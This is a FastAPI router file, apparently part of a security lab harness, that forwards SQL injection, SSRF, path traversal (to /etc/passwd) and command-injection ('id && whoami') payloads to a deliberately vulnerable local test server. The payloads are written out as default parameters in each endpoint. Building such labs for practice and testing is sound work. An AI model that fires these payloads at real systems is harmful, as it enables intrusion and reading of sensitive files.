from fastapi import APIRouter, Query, Body, HTTPException
import httpx

router = APIRouter()

LETHAL_LAB_URL = "http://127.0.0.1:9090"

@router.get("/probe")
async def probe_lethal_lab():
    """Consulta o status do laboratório letal de pesquisa."""
    async with httpx.AsyncClient(timeout=3.0) as client:
        try:
            res = await client.get(f"{LETHAL_LAB_URL}/api/v1/status")
            return res.json()
        except Exception as e:
            return {"status": "offline", "error": str(e), "hint": "Execute lethal_lab.py na porta 9090"}

@router.get("/vector/sqli")
async def test_sqli(q: str = Query("' UNION SELECT 1,version()--", description="Payload SQLi")):
    async with httpx.AsyncClient(timeout=3.0) as client:
        try:
            res = await client.get(f"{LETHAL_LAB_URL}/api/v1/search", params={"q": q})
            return {"vector": "SQLi", "payload": q, "response": res.json()}
        except Exception as e:
            raise HTTPException(status_code=500, detail=str(e))

@router.get("/vector/ssrf")
async def test_ssrf(url: str = Query("http://127.0.0.1/internal/flag", description="Alvo SSRF")):
    async with httpx.AsyncClient(timeout=3.0) as client:
        try:
            res = await client.get(f"{LETHAL_LAB_URL}/api/v1/fetch-url", params={"url": url})
            return {"vector": "SSRF", "target": url, "response": res.json()}
        except Exception as e:
            raise HTTPException(status_code=500, detail=str(e))

@router.get("/vector/lfi")
async def test_lfi(file: str = Query("../../../etc/passwd", description="Arquivo alvo LFI")):
    async with httpx.AsyncClient(timeout=3.0) as client:
        try:
            res = await client.get(f"{LETHAL_LAB_URL}/api/v1/read-report", params={"file": file})
            return {"vector": "LFI", "file": file, "response": res.json()}
        except Exception as e:
            raise HTTPException(status_code=500, detail=str(e))

@router.post("/vector/rce")
async def test_rce(cmd: str = Body("id && whoami", embed=True)):
    async with httpx.AsyncClient(timeout=3.0) as client:
        try:
            res = await client.post(f"{LETHAL_LAB_URL}/api/v1/diagnostics", json={"cmd": cmd})
            return {"vector": "RCE", "command": cmd, "response": res.json()}
        except Exception as e:
            raise HTTPException(status_code=500, detail=str(e))
